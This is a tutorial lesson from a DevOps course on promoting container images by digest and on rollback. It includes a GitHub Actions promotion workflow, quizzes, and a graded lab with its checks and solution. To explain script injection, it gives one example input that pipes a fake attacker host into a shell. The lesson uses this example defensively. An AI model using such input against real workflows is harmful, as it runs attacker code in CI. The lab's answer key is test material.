---
id: promote-by-digest
title: Promote by digest
summary: "The image that passed staging is the one that should reach production, byte for byte. Learn to promote a digest from one environment to the next by moving a tag or copying between registries without rebuilding, which tools keep attestations and signatures on the way, how a workflow_dispatch workflow with a production environment asks for approval and takes the digest as an input without letting it inject shell, and how rolling back is promoting an older digest."
minutes: 15
objectives:
  - Promote an image by moving an environment tag or copying it to another registry, with its digest unchanged
  - Know which copy tools keep attestations and which also keep signatures and other referrers
  - Write a workflow_dispatch promotion with a validated digest input and a protected environment
  - Roll back by promoting an earlier digest, and keep the record that makes it possible
sources:
  - title: "docker buildx imagetools create"
    url: https://docs.docker.com/reference/cli/docker/buildx/imagetools/create/
  - title: "GitHub Actions: environments"
    url: https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments
  - title: "GitHub Actions: script injections"
    url: https://docs.github.com/en/actions/concepts/security/script-injections
resources:
  - title: "crane copy and crane tag"
    url: https://github.com/google/go-containerregistry/blob/main/cmd/crane/doc/crane.md
    kind: tool
    note: "Copying images between registries, and tagging a digest in place without moving any data."
  - title: "oras cp"
    url: https://oras.land/docs/commands/oras_cp/
    kind: tool
    note: "Copying an image with its referrers, such as signatures and SBOMs, using -r."
  - title: "workflow_dispatch"
    url: https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows#workflow_dispatch
    kind: reference
    note: "Manually started workflows and their typed inputs."
---

## Promotion moves a digest

A pipeline builds once, and the image then passes through environments: staging, perhaps a canary, then production. **Promotion** is telling the next environment to run the same image. Rebuilding for it would produce another image, with other layers and another digest, that nobody tested.

There are two common shapes:

- **Environment tags in one repository.** `acme/web:staging` and `acme/web:prod` point at digests, and promoting moves `prod` to the digest `staging` has. Deployments still pin the digest, not the tag; the tag records what each environment should run.
- **A registry per environment.** Production pulls only from a registry that CI alone can write to, and promoting copies the image there, digest unchanged.

```diagram promote-digest
```

## Copying without changing

| Tool | Command | Keeps |
| --- | --- | --- |
| Buildx | `docker buildx imagetools create -t acme/web:prod acme/web@sha256:…` | the index, its platforms and attestation manifests |
| crane | `crane tag acme/web@sha256:… prod` | the same, and moves no data: it only adds a tag |
| crane | `crane copy acme/web@sha256:… prod.example.com/web:1.4.2` | the index and everything in it |
| ORAS | `oras cp -r acme/web@sha256:… prod.example.com/web:1.4.2` | the index and its **referrers**: cosign signatures, SBOMs and VEX attached to it |
| skopeo | `skopeo copy --all --preserve-digests docker://… docker://…` | every platform, and fails rather than change a digest |

BuildKit's provenance and SBOM live in the index, so every tool that copies the index keeps them. Signatures made with cosign or Notation are separate artifacts that **refer** to the image, and only a copy that follows referrers, `oras cp -r` or `cosign copy`, brings them along. The supply chain module signed an image again after promoting it for this reason. Copying within one registry, or tagging in place, keeps the referrers where they are.

`docker pull`, `docker tag` and `docker push` is not a promotion: it takes only the host's platform, and with the classic image store it pushes a new manifest under a new digest.

```quiz
id: promote-copy
question: "An image signed with cosign is promoted to the production registry with `docker buildx imagetools create`. The deployment's policy requires a valid signature and rejects it. Why?"
options:
  - "imagetools create changes the digest"
  - text: "The signature is a separate artifact that refers to the image, and imagetools create copies only the index; `oras cp -r` would have brought it"
    correct: true
  - "Signatures only work on Docker Hub"
  - "The production registry strips attestations"
explain: "The digest is unchanged, but the referrers stayed in the source registry. Copy with -r, or sign again in the target."
```

## A promotion workflow

Promotion is a decision, so it is usually started by a person, with the digest to promote:

```yaml title=".github/workflows/promote.yml"
name: promote

on:
  workflow_dispatch:
    inputs:
      digest:
        description: "The digest to put in production, sha256:…"
        required: true
        type: string

concurrency: promote-production

jobs:
  promote:
    runs-on: ubuntu-latest
    environment: production
    env:
      IMAGE: acme/web
      DIGEST: ${{ inputs.digest }}
    steps:
      - name: Check the input
        run: |
          [[ "$DIGEST" =~ ^sha256:[0-9a-f]{64}$ ]] || { echo "::error::not a digest: $DIGEST"; exit 1; }

      - name: Check the signature
        run: cosign verify --key cosign.pub "$IMAGE@$DIGEST" > /dev/null

      - name: Move prod
        run: docker buildx imagetools create -t "$IMAGE:prod" "$IMAGE@$DIGEST"
```

- **`environment: production`** holds the job until the environment's rules allow it: required reviewers approve it, a wait timer passes, or only certain branches may deploy. The environment's secrets, such as the production registry's token, exist only in jobs that name it.
- **`concurrency`** runs one promotion at a time, so two approvals cannot race.
- **The input goes through `env`.** `${{ inputs.digest }}` written straight into a `run:` script is pasted into the shell before it runs, so an input like `x"; curl evil.example | sh; "` becomes commands. As an environment variable it is only ever data, and the first step rejects anything that is not a digest.
- **`workflow_run`** or a deployment's success can start the same workflow for staging, with the digest from the build job's output.

With act, `--input` sets an input:

```console
$ act workflow_dispatch --input digest=sha256:3f1c9a4be2d7…
```

```command
id: act-dispatch
question: "Run the workflow_dispatch workflows with the input `digest` set to `sha256:abc`."
accept:
  - act workflow_dispatch --input digest=sha256:abc
  - act workflow_dispatch --input=digest=sha256:abc
pattern: '^act workflow_dispatch --input[ =]digest=sha256:abc$'
```

```quiz
id: injection
question: "Why does the workflow read the digest from `$DIGEST` instead of writing `${{ inputs.digest }}` in the `run:` script?"
options:
  - "Expressions are not allowed in run scripts"
  - "Environment variables are faster"
  - text: "The expression is pasted into the script before the shell runs it, so a crafted input becomes commands; a variable stays data"
    correct: true
  - "act does not support inputs in expressions"
explain: "It is the same script injection as with pull request titles. Pass untrusted values through env, and quote them."
```

## Rolling back

Because every environment runs a digest, rolling back is a promotion of an older one. That needs the history: which digest ran where, and when. GitHub keeps it as the environment's deployments; a registry keeps it only while the old images are not deleted. Keep the `sha-…` tags or release tags of everything that reached production, and keep old digests out of the registry's cleanup rules.

```mistakes
- **Rebuilding for production.** Another digest, never tested. Promote the one that passed.
- **Pull, tag and push.** One platform, and a new digest with the classic store. Copy registry to registry.
- **Copying a signed image without its referrers.** Use `oras cp -r`, or sign again.
- **`${{ inputs.… }}` inside `run:`.** Pass inputs through `env` and validate them.
- **Deploying the environment tag.** Resolve it to its digest and deploy that.
```

## Practice

```exercise
id: promote-workflow
title: A promotion that checks its input
prompt: |
  The button below starts a registry on `localhost:5000`, pushes `localhost:5000/lab/app:1` with a provenance attestation, and creates `/root/lab/ci/promote`, a Git repository.

  Write `.github/workflows/promote.yml` with one job, `promote`, that runs on `workflow_dispatch` with a required string input `digest`, in the environment `production`, and:

  - fails if the input is not `sha256:` followed by 64 lowercase hex digits, reading it through an environment variable
  - points `localhost:5000/lab/app:prod` at `localhost:5000/lab/app@<digest>` without changing the digest

  The checker runs `act workflow_dispatch --input digest=<the digest of lab/app:1>`, then `act workflow_dispatch --input digest=latest`, which leave their output in `/tmp/act-good.log` and `/tmp/act-bad.log`.
file: /root/lab/ci/promote/.github/workflows/promote.yml
lang: yaml
starter: |
  name: promote

  on:
    workflow_dispatch:

  jobs:
    promote:
      runs-on: ubuntu-latest
      steps:
        - run: echo "promote something"
lint:
  - name: It has a digest input
    match: 'digest:'
  - name: It runs in the production environment
    match: 'environment: *production'
setup: |
  @include shared/promote.sh
before: |
  @include shared/promote.sh
  d=$(docker buildx imagetools inspect localhost:5000/lab/app:1 --format '{{json .Manifest}}' | jq -r .digest)
  echo "$d" > /tmp/promote.digest
  act workflow_dispatch --input "digest=$d" > /tmp/act-good.log 2>&1; echo $? > /tmp/act-good.exit
  act workflow_dispatch --input digest=latest > /tmp/act-bad.log 2>&1; echo $? > /tmp/act-bad.exit
checks:
  - name: actionlint finds nothing
    run: cd /root/lab/ci/promote && actionlint && echo clean
    expect: clean
  - name: The run with the digest succeeds
    run: |
      c=$(cat /tmp/act-good.exit); echo "$c"
      [ "$c" = 0 ] || grep -aE 'Job failed|::error|❌|Error: ' /tmp/act-good.log | tail -4
    expect: "0"
  - name: prod has the digest of lab/app:1
    run: '[ "$(docker buildx imagetools inspect localhost:5000/lab/app:prod --format "{{json .Manifest}}" | jq -r .digest)" = "$(cat /tmp/promote.digest)" ] && echo same digest'
    expect: same digest
  - name: prod keeps the provenance attestation
    run: docker buildx imagetools inspect localhost:5000/lab/app:prod --raw | jq '[.manifests[] | select(.annotations["vnd.docker.reference.type"] == "attestation-manifest")] | length'
    expect: "1"
  - name: The run with digest=latest fails
    run: '[ "$(cat /tmp/act-bad.exit)" != 0 ] && echo failed'
    expect: failed
  - name: No run script writes the input as an expression
    run: yq '.. | select(tag == "!!map" and has("run")) | .run' /root/lab/ci/promote/.github/workflows/promote.yml | grep -c 'inputs\.digest'
    expect: "0"
solution: |
  name: promote

  on:
    workflow_dispatch:
      inputs:
        digest:
          description: "The digest to put in production, sha256:…"
          required: true
          type: string

  jobs:
    promote:
      runs-on: ubuntu-latest
      environment: production
      env:
        IMAGE: localhost:5000/lab/app
        DIGEST: ${{ inputs.digest }}
      steps:
        - name: Check the input
          run: |
            [[ "$DIGEST" =~ ^sha256:[0-9a-f]{64}$ ]] || { echo "::error::not a digest: $DIGEST"; exit 1; }

        - name: Move prod
          run: docker buildx imagetools create -t "$IMAGE:prod" "$IMAGE@$DIGEST"
```
